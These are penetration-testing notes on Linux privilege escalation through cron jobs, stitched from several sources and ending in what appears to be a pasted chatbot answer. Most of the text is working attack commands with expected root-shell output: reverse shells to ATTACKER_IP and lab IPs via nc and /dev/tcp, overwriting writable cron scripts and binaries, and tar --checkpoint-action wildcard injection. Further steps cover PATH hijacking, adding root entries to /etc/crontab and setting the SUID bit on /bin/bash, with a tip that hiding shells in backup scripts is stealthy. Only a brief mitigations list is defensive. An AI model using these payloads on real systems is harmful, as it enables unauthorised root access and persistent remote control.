## 🕒 18.3.1. Abusing Cron Jobs

### 🎯 Learning Objectives
- Identify writable scripts used in cron jobs
- Modify scheduled tasks to achieve **privilege escalation**
- Gain root shell via automated reverse shell injection

---

### 🔍 Step 1: Locate Cron Jobs

Check `/var/log/syslog` for cron activity:
```bash
grep "CRON" /var/log/syslog
```

📌 Example Output:
```
CRON (root) CMD (/bin/bash /home/joe/.scripts/user_backups.sh)
```

🧠 **Root is executing a script** every minute → ⏱ cronjob goldmine.

---

### 🔍 Step 2: Inspect Script Content & Permissions

```bash
cat /home/joe/.scripts/user_backups.sh
ls -lah /home/joe/.scripts/user_backups.sh
```

📌 Permissions Example:
```
-rwxrwxrw- 1 root root 49 Aug 25 05:12 user_backups.sh
```

🧨 World-writable = ANY USER can hijack this script.

---

### 🧬 Step 3: Inject Reverse Shell Payload

Modify the script:
```bash
echo "rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.11.0.4 1234 >/tmp/f" >> /home/joe/.scripts/user_backups.sh
```

📌 Full Example:
```bash
#!/bin/bash
cp -rf /home/joe/ /var/backups/joe/
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.11.0.4 1234 >/tmp/f
```

---

### 🧲 Step 4: Start Listener on Kali

```bash
nc -lnvp 1234
```

📌 Expected Result:
```
connect to [192.168.118.2] from (UNKNOWN) [192.168.50.214]
# id
uid=0(root) gid=0(root) groups=0(root)
```

✅ You now have **root shell access** via cron exploitation!

---

### 🧠 Key Takeaways

- World-writable cron scripts are **critical vulnerabilities**
- Root-executed cron jobs run with **elevated privileges**
- Reverses are stealthy when dropped into backup scripts or automation tasks

---

### 🧰 Tools Used
- `grep /var/log/syslog`
- `ls -lah`
- `nc`
- `bash` / `echo`

---

### ⚠️ Notes
- Always inspect `/etc/crontab`, `/etc/cron.*`, and `/var/log/syslog`
- Watch for user-home scripts executed by `root`
- Don't assume script owners = script authors 👀

Next up: Escalating via **setuid binaries** or **misconfigured file ownership** 🔒


## **Finding Cron Jobs**

### **System-Wide Cron Jobs**

```
cat /etc/crontab 
ls -la /etc/cron.d/ 
ls -la /var/spool/cron/crontabs 
find /etc/cron* -type f -ls
```

### **User Cron Jobs**

```
crontab -l ls -la /var/spool/cron/
```

### **Check Running Cron Processes**

```
ps aux | grep cron
```

---

## 🛠️ **Exploitable Cronjob Misconfigurations**

### 🏴‍☠️ **1. Writable Script or Executable in Cron Job**

#### 🛠️ **Exploitation**

If a cron job runs a script that is writable by a low-privileged user:

```
ls -la /path/to/script.sh
```

If writable (`-rw-rw-r--` or similar), inject a reverse shell:


```
echo "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> /path/to/script.sh
```

Then, start a listener:

`nc -lvnp 4444`

---

### 🚀 **2. Cron Job Running a Writable Binary**

#### 🛠️ **Exploitation**

Check for writable binaries executed in cron jobs:

```
ls -la /usr/bin/vulnerable_binary
```

Replace it with a malicious binary:

```
echo -e '#!/bin/bash\n/bin/bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' > /usr/bin/vulnerable_binary chmod +x /usr/bin/vulnerable_binary
```

Wait for the cron job to execute.

---

### 🛠️ **3. Wildcard Injection (Tar, Rsync, etc.)**

If the cron job runs something like:

```
tar -cf /backup/*.tar /home/user/files/*
```

And we can write to `/home/user/files/`, exploit it:

```
echo "bash -i >& /dev/tcp/192.168.45.184/4444 0>&1" > shell.sh chmod +x shell.sh echo -e "--checkpoint-action=exec=sh shell.sh\n--checkpoint=1" > /home/user/files/exploit
```

```
echo "/bin/chmod 4755 /bin/bash" > shell.sh
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > --checkpoint=1

```
Wait for the cron job to trigger.

---

### 🛠️ **4. Abusing Cron Job Path Manipulation**

If a cron job runs an unsanitized command like:

```
#!/bin/bash backup
```

And `backup` isn’t a full path (`/usr/bin/backup`), we can create a fake version:


```
echo '#!/bin/bash\n/bin/bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' > /tmp/backup chmod +x /tmp/backup export PATH=/tmp:$PATH
```

Wait for the cron job to run.

---

### 🔥 **5. Exploiting Misconfigured Permissions**

If `crontab` allows a user to modify the root cron:

```
echo "* * * * * root bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> /etc/crontab
```

Or:

```
echo "* * * * * root /tmp/root_shell.sh" >> /etc/crontab
```

Create `/tmp/root_shell.sh`:

```
echo '#!/bin/bash' > /tmp/root_shell.sh echo 'chmod u+s /bin/bash' >> /tmp/root_shell.sh chmod +x /tmp/root_shell.sh
```

Wait for execution and escalate privileges.

---

### ✅ **Mitigations**

- Use **absolute paths** in cron jobs.
- Restrict write permissions (`chmod 600` for scripts).
- Remove wildcard usage (`*`).
- Use `root`-only cron jobs (`crontab -e -u root`).

---

## **🛠️ Quick Commands Cheat Sheet**

|**Technique**|**Command**|
|---|---|
|List system cron jobs|`cat /etc/crontab`|
|List user cron jobs|`crontab -l`|
|Check writable scripts|`ls -la /path/to/script.sh`|
|Inject reverse shell|`echo 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' >> script.sh`|
|Exploit wildcard in `tar`|`echo -e "--checkpoint-action=exec=sh shell.sh\n--checkpoint=1" > exploit`|
|Manipulate `$PATH`|`export PATH=/tmp:$PATH`|

---

## 🎯 **Attack Checklist**

✅ **Check for writable scripts in cron jobs**  
✅ **Look for wildcard misuse (`tar`, `rsync`)**  
✅ **Abuse PATH manipulation if possible**  
✅ **Modify system-wide cron jobs if allowed**  
✅ **Check file permissions (`ls -la`)**


Perfect. You’ve got a **confirmed root cron job** running every 2 minutes:

bash

CopyEdit

`*/2 * * * * root cd /opt/admin && tar -zxf /tmp/backup.tar.gz *`

And it's **vulnerable as hell**. Here's exactly why — and how to go root.

---

## 🚨 Vulnerability Summary

1. The job is run as **root** every 2 minutes.
    
2. It changes to `/opt/admin` and runs:
    
    bash
    
    CopyEdit
    
    `tar -zxf /tmp/backup.tar.gz *`
    
3. It uses `*` — so it will expand to **all files in `/opt/admin`**, **including maliciously named ones like `--checkpoint` or `--checkpoint-action`**.
    

---

## 🔓 Exploit Plan: `tar --checkpoint-action=exec` Injection

We'll inject flags by creating files named:

- `--checkpoint=1`
    
- `--checkpoint-action=exec=sh shell.sh`
    

And a `shell.sh` payload that gives us root.

---

## 🧨 Exploit: Step-by-Step

### 1. Go to the working directory

bash

CopyEdit

`cd /opt/admin`

### 2. Create a payload script

bash

CopyEdit

`echo '/bin/chmod +s /bin/bash' > shell.sh chmod +x shell.sh`

### 3. Inject malicious filenames

bash

CopyEdit

`touch "--checkpoint=1" touch "--checkpoint-action=exec=sh shell.sh"`

### 4. Wait 2 minutes for the cron job to run

Once it does, your `shell.sh` will be executed **as root**, setting the SUID bit on `/bin/bash`.

---

## 🧪 Root Shell

Once `/bin/bash` is SUID:

bash

CopyEdit

`ls -l /bin/bash`

You’ll see:

bash

CopyEdit

`-rwsr-xr-x 1 root root ... /bin/bash`

Now spawn a root shell:

bash

CopyEdit

`/bin/bash -p`

🔥 You are root.